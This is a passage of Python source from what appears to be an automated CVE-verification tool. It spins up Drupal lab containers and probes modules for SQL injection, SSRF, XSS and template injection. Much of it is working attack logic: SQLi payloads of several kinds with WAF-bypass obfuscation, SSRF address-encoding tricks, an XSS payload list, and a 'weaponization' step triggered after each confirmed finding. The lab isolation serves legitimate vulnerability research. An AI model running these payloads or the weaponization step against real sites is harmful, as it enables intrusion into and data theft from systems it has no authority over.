    lab = _Lab(_token())
    try:
        boot = _bootstrap_drupal_lab(lab, module_source_dir, slug, step, res, t0, budget_s,
                                     db_backend=db_backend)
        if boot is None:
            return res

        if extra_setup_script:
            step("ejecutando el script Drush adicional que esta CVE necesita (campo/nodo/View -- "
                 "ver docstring de extra_setup_script)...")
            script_path = f"/tmp/binoracle_extra_setup_{_token()}.php"
            if not lab.write_canary(script_path, extra_setup_script):
                res.detail = "no se pudo copiar el script Drush adicional al laboratorio"
                return res
            r = lab.drush("scr", script_path, timeout=120)
            if r.returncode != 0:
                res.detail = f"el script Drush adicional fallo: {(r.stderr or r.stdout or '')[:500]}"
                res.logs.append("salida del script Drush adicional:\n" + (r.stdout or "") + (r.stderr or ""))
                return res
            res.logs.append("script Drush adicional OK:\n" + (r.stdout or "")[:500])

        m = (http_method or "GET").upper()
        base_params = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "1")
        orig_value = str(base_params.get(sqli_param) or "1")

        def send(val):
            payload = dict(base_params)
            if json_key_envelope:
                # ver docstring: el valor crudo que las 4 tecnicas ya construyeron se mete en la
                # CLAVE JSON, no se manda tal cual -- json_decode() en el lado vulnerable debe
                # seguir viendo JSON valido. Escapar las comillas dobles literales es lo unico
                # que hace falta para eso con el payload REAL que esto audito (ninguna de las 4
                # tecnicas usa backslashes ni saltos de linea).
                val = json_key_envelope.replace("{key}", val.replace('"', '\\"'))
            payload[sqli_param] = val
            return boot.sub_sess.request(m, boot.base_url + endpoint,
                               data=payload if m != "GET" else None,
                               params=payload if m == "GET" else None, timeout=20)

        res.evidence.update({"login_bajo_privilegio": boot.sub_user,
                             "login_bajo_privilegio_password": boot.sub_pass,
                             "sqli_param": sqli_param, "metodo": m, "endpoint": endpoint,
                             "json_key_envelope": json_key_envelope})

        step("peticion de control (sin inyeccion)...")
        try:
            base_resp = send(orig_value)
        except Exception as e:
            res.detail = f"la peticion de control fallo: {e}"
            return res
        base_len = len(base_resp.text or "")
        # recorte de la respuesta de CONTROL (sin inyeccion) -- evidencia que lee el bucle de
        # aprendizaje-y-reintento del LLM cuando ninguna tecnica confirma nada (mismo patron que
        # verify_wordpress_sqli).
        res.evidence["respuesta_control_recorte"] = (base_resp.text or "")[:500]
        step("capturando pantalla: petición de control SQLi (sin inyección, respuesta base)...")
        _ctrl_png = _screenshot_response(boot.base_url + endpoint, m, base_resp.status_code, (base_resp.text or "")[:2000])
        if _ctrl_png:
            boot.shots.append({"png_b64": _ctrl_png,
                               "caption_es": f"Petición de control SQLi ({m} {endpoint}) — sin inyección, respuesta base",
                               "caption_en": f"SQLi control request ({m} {endpoint}) — no injection, baseline",
                               "url": boot.base_url + endpoint})
        _dialect = _sqli_dialect(db_backend)
        _is_pg = _dialect["is_pg"]
        _version_re = _dialect["version_re"]
        _error_fns = _dialect["error_fns"]
        _sleep_fn = _dialect["sleep_fn"]
        version_noise = set(re.findall(_version_re, base_resp.text or ""))
        contexts = ["'", '"', "", "')", '")']
        comments = _dialect["comments"]

        def _waf_expand_sqli_payloads(orig: str, fn: str, ctx: str, cm: str) -> list:
            """WAF-bypass variants of an error-based SQLi payload. Generic."""
            base = f"{orig}{ctx} AND {fn}{cm}"
            variants = [
                f"{orig}{ctx}/**/AND/**/{fn}{cm}",
                "".join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(
                    f"{orig}{ctx} AND {fn}{cm}")),
                f"{orig}{ctx} AND {fn.replace('extractvalue', '/*!50000extractvalue*/').replace('updatexml', '/*!50000updatexml*/')}{cm}",
                f"{orig}{ctx}\tAND\t{fn}{cm}",
                f"{orig}{ctx} AND {fn.replace('0x7e,version()', 'char(126),version()')}{cm}",
            ]
            seen = {base}
            return [v for v in variants if v not in seen and not seen.add(v)][:5]

        step(("probando error-based (CAST) para extraer version() real..." if _is_pg else
              "probando error-based (extractvalue/updatexml) para extraer version() real..."))
        error_tried = []
        error_found = None
        for ctx in contexts:
            for fn in _error_fns:
                for cm in comments:
                    payload_val = f"{orig_value}{ctx} AND {fn}{cm}"
                    try:
                        r = send(payload_val)
                    except Exception as e:
                        error_tried.append({"payload": payload_val, "error": str(e)})
                        continue
                    new_versions = set(re.findall(_version_re, r.text or "")) - version_noise
                    error_tried.append({"payload": payload_val, "status": r.status_code,
                                        "version_nueva": sorted(new_versions)})
                    if new_versions:
                        error_found = (payload_val, sorted(new_versions)[0], r)
                        break
                if error_found:
                    break
            if error_found:
                break

        # WAF bypass round when standard payloads failed and budget allows
        import time as _time_waf_d
        if not error_found and (budget_s - (_time_waf_d.time() - t0)) > 60:
            step("error-based estandar fallo — intentando variantes WAF-bypass...")
            waf_tried = []
            for ctx in contexts:
                for fn in _error_fns:
                    for cm in comments:
                        for waf_p in _waf_expand_sqli_payloads(orig_value, fn, ctx, cm):
                            try:
                                r = send(waf_p)
                            except Exception as e:
                                waf_tried.append({"payload": waf_p, "error": str(e)})
                                continue
                            new_versions = (set(re.findall(_version_re, r.text or ""))
                                            - version_noise)
                            waf_tried.append({"payload": waf_p, "status": r.status_code,
                                              "version_nueva": sorted(new_versions)})
                            if new_versions:
                                error_found = (waf_p, sorted(new_versions)[0], r)
                                break
                            if (budget_s - (_time_waf_d.time() - t0)) <= 15:
                                break
                        if error_found:
                            break
                    if error_found:
                        break
                if error_found:
                    break
            error_tried.extend(waf_tried)
            if error_found:
                step("WAF bypass exitoso: variante obfuscada funciono")
            else:
                step(f"WAF bypass: {len(waf_tried)} variantes probadas, ninguna filtro version()")

        if error_found:
            payload_val, mysql_version, r = error_found
            res.verified = True
            res.ok = True
            res.evidence["tecnica"] = "error-based"
            res.evidence["payload_ganador"] = payload_val
            res.evidence["mysql_version_extraida"] = mysql_version
            res.evidence["status_code_respuesta"] = r.status_code
            res.evidence["respuesta_cuerpo_recorte"] = (r.text or "")[:500]
            res.evidence["error_based_intentos"] = error_tried
            res.detail = (f"SQLI confirmada (error-based): el mensaje de error incluyo la "
                          f"version real de la base de datos ({mysql_version})")
            step(f"VERIFICADO (error-based): version real del motor filtrada: {mysql_version}")
            step("capturando pantalla: SQLi error-based verificado...")
            _eb_png = _screenshot_response(boot.base_url + endpoint, m, r.status_code, (r.text or "")[:2000], highlight=mysql_version)
            if _eb_png:
                boot.shots.append({"png_b64": _eb_png,
                                   "caption_es": f"VERIFICADO — SQLi error-based, versión BD filtrada: {mysql_version}",
                                   "caption_en": f"VERIFIED — SQLi error-based, DB version leaked: {mysql_version}",
                                   "url": boot.base_url + endpoint})
            res.evidence["screenshots"] = boot.shots
            return res
        res.evidence["error_based_intentos_resumen"] = (f"{len(error_tried)} combinaciones "
                                                         f"probadas, ninguna filtro version()")

        step("error-based no filtro nada; probando UNION-based (fuerza bruta de columnas)...")
        union_tried = []
        union_found = None
        for ctx in contexts:
            for cm in comments:
                for n in range(1, 9):
                    for pos in range(n):
                        cols = ["NULL"] * n
                        cols[pos] = "version()"
                        payload_val = f"{orig_value}{ctx} UNION SELECT {','.join(cols)}{cm}"
                        try:
                            r = send(payload_val)
                        except Exception as e:
                            union_tried.append({"payload": payload_val, "error": str(e)})
                            continue
                        new_versions = set(re.findall(_version_re, r.text or "")) - version_noise
                        union_tried.append({"payload": payload_val, "status": r.status_code,
                                            "version_nueva": sorted(new_versions)})
                        if new_versions:
                            union_found = (payload_val, sorted(new_versions)[0], r)
                            break
                    if union_found:
                        break
                if union_found:
                    break
            if union_found:
                break

        if union_found:
            payload_val, mysql_version, r = union_found
            res.verified = True
            res.ok = True
            res.evidence["tecnica"] = "union-based"
            res.evidence["payload_ganador"] = payload_val
            res.evidence["mysql_version_extraida"] = mysql_version
            res.evidence["status_code_respuesta"] = r.status_code
            res.evidence["respuesta_cuerpo_recorte"] = (r.text or "")[:500]
            res.evidence["union_intentos"] = union_tried
            res.detail = (f"SQLI confirmada (UNION-based): la base de datos devolvio su "
                          f"version real ({mysql_version}) dentro de la respuesta")
            step(f"VERIFICADO (UNION-based): version real del motor filtrada: {mysql_version}")
            _add_shot(boot, boot.base_url + endpoint, m, r.status_code, r.text or "",
                       "VERIFICADO — SQLi UNION-based, version={mysql_version}", highlight=mysql_version)
            res.evidence["screenshots"] = boot.shots
            return res
        res.evidence["union_intentos_resumen"] = (f"{len(union_tried)} combinaciones probadas, "
                                                   f"ninguna filtro version()")

        step("UNION no filtro nada; probando boolean-based (diferencial TRUE/FALSE)...")
        pairs = [
            (f"{orig_value}' OR '1'='1", f"{orig_value}' OR '1'='2"),
            (f"{orig_value}' AND '1'='1", f"{orig_value}' AND '1'='2"),
            (f'{orig_value}" OR "1"="1', f'{orig_value}" OR "1"="2'),
            (f"{orig_value}') OR ('1'='1", f"{orig_value}') OR ('1'='2"),
            (f"{orig_value} OR 1=1", f"{orig_value} OR 1=2"),
        ]
        bool_tried = []
        consistent_diffs = 0
        for true_p, false_p in pairs:
            try:
                rt = send(true_p)
                rf = send(false_p)
            except Exception as e:
                bool_tried.append({"true": true_p, "false": false_p, "error": str(e)})
                continue
            lt, lf = len(rt.text or ""), len(rf.text or "")
            threshold = max(20, 0.05 * base_len)
            differs = (rt.status_code != rf.status_code) or (abs(lt - lf) > threshold)
            matches_base = abs(lt - base_len) <= threshold
            bool_tried.append({"true": true_p, "false": false_p, "status_true": rt.status_code,
                               "status_false": rf.status_code, "len_true": lt, "len_false": lf,
                               "difiere": differs, "true_coincide_con_base": matches_base})
            if differs and matches_base:
                consistent_diffs += 1
        res.evidence["boolean_intentos"] = bool_tried

        if consistent_diffs >= 2:
            res.verified = True
            res.ok = True
            res.evidence["tecnica"] = "boolean-blind-differential"
            res.detail = (f"SQLI probable (boolean-blind, diferencial): {consistent_diffs}/"
                          f"{len(pairs)} pares TRUE/FALSE mostraron una diferencia consistente")
            step(f"VERIFICADO (boolean-blind): {consistent_diffs}/{len(pairs)} pares mostraron "
                 f"diferencia consistente")
            _add_shot(boot, boot.base_url + endpoint, m, 200, f"boolean-blind: {consistent_diffs}/{len(pairs)} pares con diferencia",
                       "VERIFICADO — SQLi boolean-blind diferencial", highlight="")
            res.evidence["screenshots"] = boot.shots
            return res

        step(f"boolean-blind no mostro diferencia; probando time-based blind ({_sleep_fn})...")
        timing_pairs = [
            (f"{orig_value}' AND {_sleep_fn}(5)-- -", f"{orig_value}' AND {_sleep_fn}(0)-- -"),
            (f"{orig_value} AND {_sleep_fn}(5)-- -", f"{orig_value} AND {_sleep_fn}(0)-- -"),
            (f"{orig_value}' OR {_sleep_fn}(5)-- -", f"{orig_value}' OR {_sleep_fn}(0)-- -"),
            # forma real auditada contra CVE-2026-15081 (location_selector <1.3.0, ver docstring
            # de json_key_envelope): aqui NO sirve un comentario de cierre -- el propio codigo
            # vulnerable antepone un '"' suelto justo despues del valor inyectado (literal de su
            # plantilla PHP), y comentar hasta fin de linea con '-- ' se come de paso el
            # parentesis de cierre de la subconsulta que Views agrega DESPUES en la MISMA linea
            # (confirmado en vivo: provoca un 1064 por parentesis sin cerrar). La cadena que SI
            # funciono de verdad reabre con una comilla simple suelta al final, que absorbe ese
            # '"' suelto como contenido literal y deja que la comilla y el parentesis de cierre
            # YA FIJOS de la plantilla vuelvan a jugar su papel normal -- sin comentario alguno.
            # Forma MySQL-especifica (auditada en vivo contra ese CVE real) -- se deja literal con
            # SLEEP() sin generalizar a _sleep_fn porque esa forma concreta nunca se dio en
            # Postgres; en un lab Postgres este par simplemente no coincide (coste: 1 par de mas).
            (f"{orig_value}' OR SLEEP(5) OR '", f"{orig_value}' OR SLEEP(0) OR '"),
        ]
        # Real gap encontrado auditando CVE-2026-15081 (ver json_key_envelope/timing_pairs
        # arriba): de las 4 formas de arriba, SOLO UNA es sintacticamente capaz de llegar al
        # sumidero vulnerable de este CVE real -- las otras 3 ni siquiera producen una consulta
        # valida contra el. Exigir "2 de N pares DISTINTOS" (como tenia este bucle antes) nunca
        # puede pasar aqui aunque la inyeccion sea 100% real, porque solo 1 de los 4 pares tiene
        # alguna chance. genericverify.py's verify_generic_sqli_blind ya resuelve exactamente
        # esto de otra forma, mas rigurosa: exige 2 repeticiones INDEPENDIENTES DEL MISMO payload
        # ganador por encima del umbral, en vez de que acuerden pares distintos -- mas fuerte
        # contra ruido real (2 pruebas del mismo payload, no una prueba de 2 payloads diferentes)
        # y no depende de que mas de una FORMA sea valida para el objetivo real. Replicado aqui.
        timing_tried = []
        winner = None
        # Cada par cuesta 1 peticion rapida + 2 SLEEP(5) reales (~10-11s incluso sin match);
        # sin deadline, 4 pares pueden acercarse a ~44s de tiempo real -- se respeta budget_s
        # igual que _bootstrap_drupal_lab ya hace antes de llegar aqui.
        _tb_deadline = t0 + budget_s
        for slow_p, fast_p in timing_pairs:
            if time.time() >= _tb_deadline:
                step("SQLi time-based: presupuesto de tiempo agotado antes de probar todos los "
                     "pares SLEEP -- se omiten los restantes.")
                break
            try:
                t0_f = time.time()
                send(fast_p)
                fast_s = time.time() - t0_f
                t0_s1 = time.time()
                send(slow_p)
                slow_s1 = time.time() - t0_s1
                t0_s2 = time.time()
                send(slow_p)
                slow_s2 = time.time() - t0_s2
            except Exception as e:
                timing_tried.append({"slow": slow_p, "fast": fast_p, "error": str(e)})
                continue
            delayed = (slow_s1 - fast_s) >= 3.5 and (slow_s2 - fast_s) >= 3.5
            timing_tried.append({"slow": slow_p, "fast": fast_p, "fast_s": round(fast_s, 2),
                                 "slow_s_1": round(slow_s1, 2), "slow_s_2": round(slow_s2, 2),
                                 "retraso_consistente_2_repeticiones": delayed})
            if delayed:
                winner = (slow_p, fast_s, slow_s1, slow_s2)
                break
        res.evidence["timing_intentos"] = timing_tried

        if winner:
            slow_p, fast_s, slow_s1, slow_s2 = winner
            res.verified = True
            res.ok = True
            res.evidence["tecnica"] = "time-based-blind"
            res.evidence["payload_ganador"] = slow_p
            res.evidence["tiempo_base_s"] = round(fast_s, 2)
            res.evidence["tiempo_1_ganador_s"] = round(slow_s1, 2)
            res.evidence["tiempo_2_ganador_s"] = round(slow_s2, 2)
            res.detail = (f"SQLI confirmada (time-based blind): sqli_param={slow_p!r} retraso la "
                          f"respuesta de forma CONSISTENTE en 2 repeticiones independientes "
                          f"(~{round((slow_s1 + slow_s2) / 2, 1)}s contra una base de "
                          f"~{round(fast_s, 2)}s) -- no es ruido de red/Docker")
            step(f"VERIFICADO (time-based blind): {slow_p!r} retraso consistente en 2 "
                 f"repeticiones independientes")
        else:
            res.ok = True
            res.detail = (f"error-based ({len(error_tried)}) y UNION-based ({len(union_tried)}) "
                          f"no filtraron version(), boolean-blind no mostro diferencia "
                          f"consistente ({consistent_diffs}/{len(pairs)}) y ningun payload "
                          f"time-based blind de los {len(timing_pairs)} probados retraso la "
                          f"respuesta de forma consistente en 2 repeticiones independientes -- "
                          f"la inyeccion SQL no se confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_drupal_ssrf(
    module_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, url_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Sexta clase de Drupal ("poco a poco"): equivalente a verify_wordpress_ssrf. Mismo listener
    interno en la red del laboratorio y las mismas variantes de codificacion de IP/host (literal,
    decimal, hex, octal, trucos de userinfo) -- ver la version de WordPress para el detalle."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(module_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    url_param = url_param_hint or _pick_param(parameters, _URL_HINTS)
    if not url_param:
        res.detail = "no se identifico el parametro que lleva la URL/recurso remoto"
        res.limitations.append("la verificacion de SSRF necesita saber que parametro lleva la "
                               "URL remota; afina 'parameters' en la hipotesis del LLM o pasalo "
                               "a mano (url_param_hint)")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_drupal_lab(lab, module_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        step("levantando el contenedor 'callback' (listener) en la red interna del laboratorio...")
        listener = lab.start_listener()
        if not listener:
            res.detail = "no se pudo levantar el contenedor listener para SSRF"
            return res

        listener_ip = lab.container_ip(lab.listener)
        m = (http_method or "GET").upper()
        found = False
        tried = []

        def build_urls(tok: str) -> List[str]:
            path = f"binoracle-ssrf-{tok}"
            urls = [f"http://{lab.listener}:8080/{path}"]
            if listener_ip:
                parts = [int(x) for x in listener_ip.split(".")]
                dec = (parts[0] << 24) + (parts[1] << 16) + (parts[2] << 8) + parts[3]
                hexip = "0x" + "".join(f"{x:02x}" for x in parts)
                octip = "0" + ".".join(f"{x:03o}" for x in parts)
                urls += [
                    f"http://{listener_ip}:8080/{path}", f"http://{dec}:8080/{path}",
                    f"http://{hexip}:8080/{path}", f"http://{octip}:8080/{path}",
                    f"http://trusted-host@{listener_ip}:8080/{path}",
                    f"http://{listener_ip}:8080@evil.invalid/{path}",
                    f"http://{lab.listener}.:8080/{path}",
                ]
            return urls

        first_resp_captured = False
        for attempt_url in build_urls(_token()):
            token = attempt_url.rsplit("binoracle-ssrf-", 1)[-1]
            payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
            payload[url_param] = attempt_url
            step(f"probando {m} {endpoint} con {url_param}={attempt_url!r}...")
            entry = {"url": attempt_url, "token": token}
            try:
                resp = boot.sub_sess.request(m, boot.base_url + endpoint,
                                   data=payload if m != "GET" else None,
                                   params=payload if m == "GET" else None, timeout=20)
                entry["status"] = resp.status_code
                if not first_resp_captured:
                    res.evidence["respuesta_muestra_primer_intento"] = (resp.text or "")[:500]
                    first_resp_captured = True
                    _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       "petición de control — SSRF", highlight="")
            except Exception as e:
                entry["peticion_error"] = str(e)
            time.sleep(2)
            log = lab.listener_log()
            entry["token_en_log"] = token in log
            tried.append(entry)
            if token in log:
                found = True
                res.evidence["callback_url_ganadora"] = attempt_url
                res.evidence["token_ganador"] = token
                res.evidence["listener_log_recorte"] = log[:1000]
                _add_shot(boot, boot.base_url + endpoint, m, 200, f"listener recibio token: {token}\n{log[:300]}",
                       "VERIFICADO — SSRF, callback con token={token}", highlight="")
                break

        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "url_param": url_param, "listener_ip": listener_ip,
            "metodo": m, "endpoint": endpoint, "intentos": tried,
        })

        if found:
            res.verified = True
            res.ok = True
            res.detail = (f"SSRF confirmado: el listener interno recibio una conexion con el "
                          f"token exacto tras la peticion con {url_param}="
                          f"{res.evidence['callback_url_ganadora']!r}")
            step(f"VERIFICADO: el listener interno recibio el token "
                 f"'{res.evidence['token_ganador']}'.")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} variantes de URL/codificacion y ninguna "
                          f"hizo que el token llegara al listener interno -- el SSRF no se "
                          f"confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_drupal_xss(
    module_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, xss_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Septima clase de Drupal ("poco a poco"): equivalente a verify_wordpress_xss. Reusa
    _xss_render() de wpverify.py tal cual (es CMS-agnostico: solo necesita base_url/endpoint/
    metodo/params/cookies) -- mismo catalogo de payloads de contexto HTML/atributo/JS-string/URI."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(module_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    xss_param = xss_param_hint or _pick_param(parameters, _XSS_HINTS)
    if not xss_param:
        res.detail = "no se identifico el parametro donde se refleja el payload"
        res.limitations.append("la verificacion de XSS necesita saber que parametro se refleja; "
                               "afina 'parameters' en la hipotesis del LLM o pasalo a mano "
                               "(xss_param_hint)")
        return res

    try:
        from playwright.sync_api import sync_playwright  # noqa: F401
    except Exception:
        res.available = False
        res.detail = ("Playwright no esta instalado: la verificacion de XSS necesita un "
                     "navegador real para confirmar EJECUCION")
        res.limitations.append("verificacion dinamica NO intentada: falta Playwright "
                               "(pip install playwright && playwright install chromium)")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_drupal_lab(lab, module_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        from urllib.parse import urlsplit
        host = urlsplit(boot.base_url).hostname or "127.0.0.1"
        cookies = [{"name": c.name, "value": c.value, "domain": host, "path": "/"}
                  for c in boot.sub_sess.cookies]

        token = _token()
        marker = f"binoracle-xss-{token}"
        js = f"document.title='{marker}'"
        attempts = [
            f"<script>{js}</script>", f"<img src=x onerror=\"{js}\">", f"<svg onload=\"{js}\">",
            f"<body onload=\"{js}\">", f"<iframe src=\"javascript:{js}\"></iframe>",
            f"<details open ontoggle=\"{js}\">x</details>",
            f"\"><script>{js}</script>", f"'><script>{js}</script>",
            f"\" onmouseover=\"{js}\" x=\"", f"' onmouseover='{js}' x='",
            f"';{js};//", f'";{js};//', f"</script><script>{js}</script>",
            f"<ScRiPt>{js}</sCrIpT>", f"<svg/onload=\"{js}\">",
        ]
        attempts += load_xss_payloads(js)

        m = (http_method or "GET").upper()
        found = False
        tried = []
        # UN SOLO navegador para todos los intentos (ver _XssBrowserSession en wpverify.py) --
        # arrancar un Chromium por payload, con las ~500+ variantes de payload_kb.py sumadas,
        # tarda minutos; el coste real es el arranque del propio navegador.
        step(f"arrancando Chromium headless (se reutiliza para los {len(attempts)} intentos)...")
        with _XssBrowserSession() as xb:
            for payload_value in attempts:
                params = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
                params[xss_param] = payload_value
                title, _png = xb.render(boot.base_url, endpoint, m, params, cookies)
                tried.append({"payload": payload_value, "title_resultante": title})
                if title == marker:
                    found = True
                    res.evidence["payload_ganador"] = payload_value
                    step(f"VERIFICADO: el navegador EJECUTO el script inyectado -- document.title "
                         f"cambio exactamente a '{marker}'.")
                    break
        res.evidence.update({"login_bajo_privilegio": boot.sub_user,
                             "login_bajo_privilegio_password": boot.sub_pass,
                             "xss_param": xss_param, "token": token, "metodo": m,
                             "endpoint": endpoint, "intentos": tried})
        if found:
            res.verified = True
            res.ok = True
            res.detail = (f"XSS confirmado: el navegador real EJECUTO el script inyectado en "
                          f"{xss_param} -- document.title cambio exactamente a '{marker}'")
            _add_shot(boot, boot.base_url + endpoint, m, 200, f"XSS ejecutado: document.title='{marker}'",
                       "VERIFICADO — XSS en {xss_param}", highlight="")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} variantes de XSS para {xss_param} y en "
                          f"ninguna el navegador ejecuto el script -- el XSS no se confirmo")
            try:
                sample_params = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
                sample_params[xss_param] = attempts[0] if attempts else ""
                sample_resp = boot.sub_sess.request(
                    m, boot.base_url + endpoint,
                    data=sample_params if m != "GET" else None,
                    params=sample_params if m == "GET" else None, timeout=15)
                res.evidence["respuesta_cuerpo_recorte"] = (sample_resp.text or "")[:500]
                _add_shot(boot, boot.base_url + endpoint, m, sample_resp.status_code, sample_resp.text or "",
                       "muestra de respuesta — XSS no confirmado", highlight="")
            except Exception:
                pass
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_drupal_ssti(
    module_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, ssti_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Octava clase de Drupal ("poco a poco"): equivalente a verify_wordpress_ssti. Drupal usa
    Twig como motor de plantillas por defecto desde D8 (a diferencia del ecosistema PHP/Smarty
    tipico de WordPress), asi que la sintaxis {{ }} es la mas relevante aqui -- se mantienen las
    demas sintaxis en la lista porque un modulo puede incluir su propio motor custom."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(module_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    ssti_param = ssti_param_hint or _pick_param(parameters, _XSS_HINTS)
    if not ssti_param:
        res.detail = "no se identifico el parametro que llega al motor de plantillas"
        res.limitations.append("la verificacion de SSTI necesita saber que parametro llega a la "
                               "plantilla; afina 'parameters' en la hipotesis del LLM o pasalo a "
                               "mano (ssti_param_hint)")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_drupal_lab(lab, module_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        a, b = secrets.randbelow(90) + 10, secrets.randbelow(90) + 10
        expected = a * b
        mul = f"{a}*{b}"
        attempts = [
            f"{{{{{mul}}}}}", f"${{{mul}}}", f"#{{{mul}}}", f"<%= {mul} %>",
            f"{{{mul}}}", f"${{{{{mul}}}}}", f"<#if true>${{{mul}}}</#if>",
            f"}}{{{mul}}}{{", f"'}}{{{mul}}}{{'", f'"}}{{{mul}}}{{"', f"-}}{{{mul}}}{{-",
            f"\">{{{{{mul}}}}}<\"",
            # Twig (Drupal moderno): el filtro |raw/|escape no aplica a una expresion sin
            # imprimir, asi que la forma basica {{ a*b }} ya cubre el caso mas comun.
            f"{{{{ {mul} }}}}",
        ]
        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "ssti_param": ssti_param, "a": a, "b": b, "producto_esperado": expected,
            "metodo": (http_method or "GET").upper(), "endpoint": endpoint,
        })

        m = (http_method or "GET").upper()
        pattern = re.compile(rf"(?<!\d){expected}(?!\d)")
        found = False
        tried = []
        first_resp_captured = False
        for payload_value in attempts:
            payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
            payload[ssti_param] = payload_value
            step(f"probando {m} {endpoint} con {ssti_param}={payload_value!r}...")
            try:
                resp = boot.sub_sess.request(m, boot.base_url + endpoint,
                                   data=payload if m != "GET" else None,
                                   params=payload if m == "GET" else None, timeout=20)
            except Exception as e:
                tried.append({"payload": payload_value, "error": str(e)})
                continue
            if not first_resp_captured:
                res.evidence["respuesta_muestra_primer_intento"] = (resp.text or "")[:500]
                first_resp_captured = True
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       "petición de control — SSTI", highlight="")
            matched = bool(pattern.search(resp.text or ""))
            tried.append({"payload": payload_value, "status": resp.status_code,
                         "producto_presente": matched})
            if matched:
                found = True
                res.evidence["payload_ganador"] = payload_value
                res.evidence["status_code_respuesta"] = resp.status_code
                res.evidence["respuesta_cuerpo_recorte"] = (resp.text or "")[:500]
                step(f"VERIFICADO: la respuesta contiene {expected} (={a}*{b}), calculado por el "
                     f"motor de plantillas.")
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                          f"VERIFICADO — SSTI: producto {expected}={a}*{b} en respuesta", highlight=str(expected))
                break
        res.evidence["intentos"] = tried
        if found:
            res.verified = True
            res.ok = True
            res.detail = (f"SSTI confirmada: la peticion con {ssti_param}="
                          f"{res.evidence['payload_ganador']!r} hizo que el motor de plantillas "
                          f"EVALUARA {a}*{b} y devolviera {expected} en la respuesta")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} sintaxis de plantilla para {ssti_param} y "
                          f"ninguna produjo el producto esperado ({a}*{b}={expected}) -- el "
                          f"SSTI no se confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_drupal_xxe(
    module_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, xml_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Novena clase de Drupal ("poco a poco"): equivalente a verify_wordpress_xxe. Mismo canario
